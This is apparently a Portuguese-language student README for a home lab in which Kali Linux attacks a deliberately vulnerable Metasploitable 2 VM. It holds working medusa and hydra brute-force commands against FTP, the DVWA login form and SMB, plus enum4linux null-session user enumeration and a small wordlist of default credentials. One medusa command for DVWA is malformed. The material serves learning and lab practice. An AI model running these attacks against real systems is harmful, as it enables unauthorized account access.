# Cybersec_DIO
Projeto prático de cibersegurança com Kali Linux, Medusa e Metasploitable 2 (VirtualBox em rede host-only). Simulação documentada de ataques de força bruta em FTP, formulário web (DVWA) e password spraying em SMB com enumeração de usuários, incluindo wordlists, comandos, validação de acessos e medidas de mitigação.
## 1. Configuração do Ambiente (VirtualBox)
| VM                   | Função                                    | Interface de Rede                | Exemplo de IP   |
| :------------------- | :---------------------------------------- | :------------------------------- | :-------------- |
| **Kali Linux**       | Atacante (`medusa`, `nmap`, `enum4linux`) | *Host-Only Adapter* (`vboxnet0`) | `192.168.56.102` |
| **Metasploitable 2** | Alvo (FTP, DVWA e SMB)                    | *Host-Only Adapter* (`vboxnet0`) | `192.168.56.103` |

### Passos no VirtualBox
1. Acesse **Ferramentas → Rede → Redes Exclusivas de Hospedeiro (Host-Only)** e confirme a sub-rede `192.168.56.0/24`.
2. Em **ambas as VMs**, configure o **Adaptador 1** como **Placa em modo exclusivo de hospedeiro (Host-Only)**.
3. Valide a conectividade a partir do Kali Linux:
Vá em Ferramentas → Rede → Redes Exclusivas de Hospedeiro (Host-Only) e confirme a rede 192.168.56.0/24 (com DHCP ativo ou IP estático).
Nas configurações de ambas as VMs, defina o Adaptador 1 como Placa em modo exclusivo de hospedeiro (Host-Only).

```bash
ifconfig
```

#### Resultado Kalinux

<img width="1732" height="630" alt="image" src="https://github.com/user-attachments/assets/4e10ba98-ce84-439a-aa1f-a07913397601" />

#### Resultado Metasploitable2

<img width="721" height="317" alt="image" src="https://github.com/user-attachments/assets/88b5aa32-f981-4485-adfb-d30de81b8eb7" />

## 2 Criando Wordlists
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
## 3. Brute-force attack com Medusa + Validação no FTP

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp -t 6
```

<img width="1360" height="747" alt="image" src="https://github.com/user-attachments/assets/c0cace68-2ee9-4efa-bde0-cad80460183d" />


## 4. Brute-force attack com Medusa + Validação no DVWA

acessar pagina web http://192.168.56.103/dvwa/login.php

### Comando do Medusa

```bash
medusa -h <ip do alvo> -U users.txt -P pass.txt - M http \  -m PAGE '/dvwa/login.php'\ -m FORM : 'username=^USER^&password=^PASS^&Login=Login \ -m 'FAIL=Login Failed ' - t 6
```

<img width="1742" height="665" alt="image" src="https://github.com/user-attachments/assets/7a56d938-18aa-485f-a71d-2cda5ad5d3e8" />
> [!NOTE]
> Tive alguns problemas porque foi necessário eu refazer essa parte em outro terminal e os resultados acabaram dando sucesso em todos porém ao refazer como outra ferramenta utilizada conseguimos achar a usuário e a senha`.
 
hydra -L users.txt -P pass.txt 192.168.56.103 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" 

<img width="960" height="732" alt="image" src="https://github.com/user-attachments/assets/80306d99-4b49-4efc-94be-b280a28d4b88" />

## 5. Brute-force attack com Medusa + Validação no SMB

### Mapeamento de serviços ativos

```bash
nmap -sV 192.168.56.103
```
<img width="937" height="630" alt="image" src="https://github.com/user-attachments/assets/96d09124-ce67-4fbd-87a1-63c5dae5b2f0" />

Portas alvos identificadas: 21/ftp (vsFTPd 2.3.4), 80/http (Apache), 139/445 (Samba smbd).
### Enumeração inicial com `enum4linux`

```bash
enum4linux -a 192.168.56.103 | tee enum4_output.txt
```
### Principais achados observados no laboratório

| Item                             | Resultado observado                                    |
| :------------------------------- | :----------------------------------------------------- |
| **Domínio / Workgroup**          | `WORKGROUP`                                            |
| **Sessão nula (*Null Session*)** | Permitida (`username ''`, `password ''`)               |
| **Serviço / SO**                 | `Samba 3.0.20-Debian`                                  |
| **Compartilhamento acessível**   | `//192.168.56.103/tmp` (`Mapping: OK`, `Listing: OK`)  |
| **Compartilhamentos negados**    | `print$`, `opt`, `ADMIN$` (`DENIED`)                   |
| **Usuários enumerados**          | 35 contas no total (maioria contas de serviço/sistema) |

Contas com **RID alto** (acima de `0xbb8` = 3000) e contas relevantes para os testes:
- `msfadmin` (`rid:[0xbb8]`) — conta padrão do Metasploitable 2
- `user` (`rid:[0xbba]`) — conta de usuário comum
- `service` (`rid:[0xbbc]`) — conta de serviço
- `root`, `postgres`, `ftp` (relevantes dependendo do serviço testado)
  
#### Extração automática dos usuários do `enum4_output.txt`

```bash
grep '^user:\[' enum4_output.txt | sed -E 's/^user:\[([^]]+)\].*/\1/' | sort -u > ~/dio-medusa-lab/wordlists/smb_users.txt
cat ~/dio-medusa-lab/wordlists/smb_users.txt
```


> [!NOTE]
> A permissão de sessão nula (`''`/`''`) no Samba permitiu listar contas e compartilhamentos sem autenticação. Na mitigação, recomenda-se configurar `restrict anonymous = 2` e `map to guest = never`.

#### Contas de usuário enumeradas:

A maioria são contas internas de sistema/serviço (bin, daemon, sys, www-data, sshd, postfix, etc.). Para o laboratório, vale priorizar as contas com RID alto (criadas para uso/aplicação, acima de 0xbb8 = 3000) e algumas contas administrativas/de serviço:

msfadmin (rid:[0xbb8]) — conta padrão do Metasploitable 2
user (rid:[0xbba]) — conta de usuário comum
service (rid:[0xbbc]) — conta de serviço
root, postgres, ftp (relevantes dependendo do serviço testado)

### Criando Wordlist

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

```bash
medusa -h <IP_METASPLOITABLE> \
  -U wordlists/smb_users.txt \
  -p "msfadmin" \
  -M smbnt -t 2
```
